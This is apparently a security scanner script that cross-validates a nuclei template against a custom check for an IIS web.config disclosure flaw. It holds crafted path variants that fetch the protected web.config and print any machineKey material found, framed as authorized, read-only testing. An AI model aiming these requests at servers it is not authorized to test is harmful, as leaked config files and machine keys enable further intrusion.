#!/usr/bin/env python3
"""Cross-validate CVE-2026-105519 detection: nuclei template vs the bespoke check.

Two independent detectors are run against the same target and their verdicts are
compared:

  A) nuclei side  — runs the controlled template
     deploy/nuclei-templates/custom/cve-2026-105519-webconfig-disclosure.yaml
     and reports whether it matched (+ any extracted machineKey material).

  B) tool side    — mirrors the logic of apps/api/src/agent/checks/iisDisclose.ts
     (the `iis_path_equiv_disclose` first-class tool): crafted-path GET variants,
     confirmed by SHA-256 (if --sha256 given) or by web.config content markers.

Why cross-validate: the nuclei template uses content heuristics (it can't compute
the file hash), while the bespoke tool can strictly confirm via --sha256. Running
both surfaces template false positives / misses and keeps the two in sync.

Authorized testing only. Read-only GETs; no writes, no RCE, no payload delivery.

Usage:
  python3 cross_verify_105519.py --target https://host --sha256 <64hex>
  python3 cross_verify_105519.py --target https://host --file web.config --insecure

Exit codes:
  0  both agree (vulnerable, or both not-vulnerable)
  1  detectors disagree (likely template false-positive/miss or variant gap)
  2  inconclusive / control-exposed / setup error
"""
import argparse
import hashlib
import http.client
import json
import os
import re
import shutil
import ssl
import subprocess
import sys
from urllib.parse import urlsplit

DEFAULT_TEMPLATE = os.path.join(
    os.path.dirname(os.path.abspath(__file__)),
    "..", "nuclei-templates", "custom", "cve-2026-105519-webconfig-disclosure.yaml",
)

# Keep in sync with the VARIANTS list in apps/api/src/agent/checks/iisDisclose.ts
VARIANTS = [
    "(X(A))/{f}.js/ssssss/..",
    "{f}.js/ssssss/..",
    "{f}::$DATA",
]
CONFIG_MARKERS = (b"<configuration", b"<system.web")


def sha256(b):
    return hashlib.sha256(b).hexdigest()


def looks_like_config(body):
    head = body[:8192]
    return all(m in head for m in CONFIG_MARKERS)


def http_get(base, path, timeout, insecure, max_bytes=1 << 20):
    parts = urlsplit(base)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise ValueError("bad --target: need http(s)://host[:port]")
    if parts.scheme == "https":
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(parts.hostname, parts.port, timeout=timeout, context=ctx)
    else:
        conn = http.client.HTTPConnection(parts.hostname, parts.port, timeout=timeout)
    try:
        conn.request(
            "GET",
            path,
            headers={"User-Agent": "cve-2026-105519-xverify/1.0", "Accept": "*/*", "Connection": "close"},
        )
        r = conn.getresponse()
        body = r.read(max_bytes)
        return {"status": r.status, "location": r.getheader("Location"), "body": body}
    finally:
        conn.close()


def tool_side(args):
    """Mirror of iis_path_equiv_disclose: direct control + crafted variants."""
    base = args.target.rstrip("/")
    nonce = os.urandom(6).hex()
    want = (args.sha256 or "").lower()

    direct = http_get(base, f"/{args.file}?rid={nonce}", args.timeout, args.insecure)
    control_hit = bool(want) and sha256(direct["body"]) == want

    tried = []
    for v in VARIANTS:
        p = v.replace("{f}", args.file)
        path = f"/{p}?rid={nonce}"
        try:
            r = http_get(base, path, args.timeout, args.insecure)
        except Exception as e:  # noqa: BLE001 - report, don't abort the sweep
            tried.append({"variant": p, "error": str(e)})
            continue
        h = sha256(r["body"])
        hit = (want and h == want) or (not want and looks_like_config(r["body"]))
        tried.append({"variant": p, "status": r["status"], "sha256": h, "hit": bool(hit)})
        if hit:
            return {"verdict": "VULNERABLE", "control": control_hit, "hit": p, "tried": tried}

    return {
        "verdict": "CONTROL-EXPOSED" if control_hit else "NOT-VULNERABLE",
        "control": control_hit,
        "tried": tried,
    }


def nuclei_side(args):
    if not shutil.which(args.nuclei):
        return {"error": f"nuclei not found on PATH: {args.nuclei}"}
    cmd = [
        args.nuclei, "-t", args.template, "-u", args.target,
        "-jsonl", "-silent", "-no-color", "-timeout", str(int(args.timeout)),
    ]
    if args.insecure:
        cmd.append("-insecure")
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, timeout=max(60, args.timeout * 6))
    except Exception as e:  # noqa: BLE001
        return {"error": str(e)}
    hits, keys = [], []
    for line in out.stdout.splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            rec = json.loads(line)
        except json.JSONDecodeError:
            continue
        hits.append(rec)
        for k in rec.get("extracted-results") or []:
            if re.fullmatch(r"[A-Fa-f0-9]{16,128}", str(k)):
                keys.append(k)
    return {"matched": bool(hits), "hits": hits, "keys": keys, "stderr": out.stderr.strip()[:400]}


def main():
    ap = argparse.ArgumentParser(description="Cross-validate CVE-2026-105519: nuclei template vs iis_path_equiv_disclose")
    ap.add_argument("--target", required=True, help="base URL, e.g. https://host[:port]")
    ap.add_argument("--file", default="web.config", help="protected file path (default: web.config)")
    ap.add_argument("--sha256", help="expected SHA-256 of the full protected file (makes tool side authoritative)")
    ap.add_argument("--template", default=os.path.normpath(DEFAULT_TEMPLATE), help="nuclei template path")
    ap.add_argument("--nuclei", default="nuclei", help="nuclei binary (default: nuclei)")
    ap.add_argument("--timeout", type=float, default=15, help="per-request timeout seconds")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification")
    args = ap.parse_args()

    if not os.path.isfile(args.template):
        print(f"[fatal] template not found: {args.template}", file=sys.stderr)
        return 2

    print(f"target   = {args.target}")
    print(f"file     = {args.file}")
    print(f"template = {args.template}")
    print(f"sha256   = {args.sha256 or '(none, tool side uses content heuristic)'}")
    print("-" * 78)

    t = tool_side(args)
    print("[tool side: iis_path_equiv_disclose mirror]")
    if t.get("control"):
        print("  control direct GET already exposes the file -> CONTROL-EXPOSED")
    for row in t.get("tried", []):
        print("  " + json.dumps(row, ensure_ascii=False))
    print(f"  => verdict: {t['verdict']}" + (f"  hit={t['hit']}" if t.get("hit") else ""))
    print("-" * 78)

    n = nuclei_side(args)
    print("[nuclei side: controlled template]")
    if "error" in n:
        print(f"  error: {n['error']}")
        print("-" * 78)
        print("RESULT: INCONCLUSIVE (nuclei side unavailable)")
        return 2
    print(f"  matched: {n['matched']}   hits: {len(n['hits'])}")
    if n.get("keys"):
        print(f"  extracted key material: {', '.join(sorted(set(n['keys'])))}")
    if n.get("stderr"):
        print(f"  stderr: {n['stderr']}")
    print("-" * 78)

    t_hit = t["verdict"] == "VULNERABLE"
    n_hit = n["matched"]

    if t["verdict"] == "CONTROL-EXPOSED":
        print("RESULT: INCONCLUSIVE — target exposes the file anonymously even without bypass;")
        print("        the path-equivalence finding cannot be isolated on this target.")
        return 2
    if t_hit and n_hit:
        print("RESULT: AGREE-VULNERABLE — both detectors confirm the disclosure.")
        return 0
    if (not t_hit) and (not n_hit):
        print("RESULT: AGREE-NOT-VULNERABLE — neither detector matched.")
        return 0
    if n_hit and not t_hit:
        print("RESULT: DISAGREE — nuclei matched but the bespoke tool did not.")
        print("        Likely template false positive (content heuristic) or a path variant the tool lacks.")
        return 1
    print("RESULT: DISAGREE — the bespoke tool matched but the nuclei template did not.")
    print("        Likely a template matcher/variant gap; inspect the successful variant above.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
